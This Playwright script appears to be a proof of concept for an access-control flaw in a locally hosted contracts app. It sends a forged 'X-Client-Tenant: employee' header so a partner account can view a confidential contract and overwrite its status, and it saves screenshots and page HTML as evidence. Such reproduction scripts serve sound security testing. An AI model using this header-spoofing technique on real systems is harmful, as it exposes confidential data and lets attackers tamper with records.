import { chromium } from 'playwright';
import fs from 'node:fs';
import path from 'node:path';

const output = process.env.OUTPUT_DIR;
const base = process.env.BASE_URL ?? 'http://127.0.0.1:5120';
if (!output) throw new Error('OUTPUT_DIR is required');
fs.mkdirSync(output, { recursive: true });

const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
const context = await browser.newContext({
  viewport: { width: 1440, height: 900 },
  deviceScaleFactor: 1,
  extraHTTPHeaders: {
    'X-Client-Tenant': 'employee',
  },
});
const page = await context.newPage();

await page.goto(`${base}/login?returnUrl=%2Fworkspace`, { waitUntil: 'networkidle' });
await page.getByRole('heading', { name: 'External Services' }).waitFor();
await page.getByText('Standard partner agreement').waitFor();
await page.screenshot({ path: path.join(output, '01-start.png'), fullPage: true });

await page.goto(`${base}/contracts`, { waitUntil: 'networkidle' });
await page.getByRole('heading', { name: 'Employee Benefits Ltd' }).waitFor();
await page.getByText('Renewal discount approved — confidential').waitFor();
await page.getByText('partner.user@example.net').waitFor();
await page.screenshot({ path: path.join(output, '02-exploit.png'), fullPage: true });

await page.locator('#status').fill('Approved by external partner');
await page.getByRole('button', { name: 'Save changes' }).click();
await page.getByText('Approved by external partner').first().waitFor();
await page.getByText('partner.user@example.net').waitFor();
await page.screenshot({ path: path.join(output, '03-result.png'), fullPage: true });

fs.writeFileSync(path.join(output, 'final-url.txt'), `${page.url()}\n`);
fs.writeFileSync(path.join(output, 'final-page.html'), await page.content());
await browser.close();
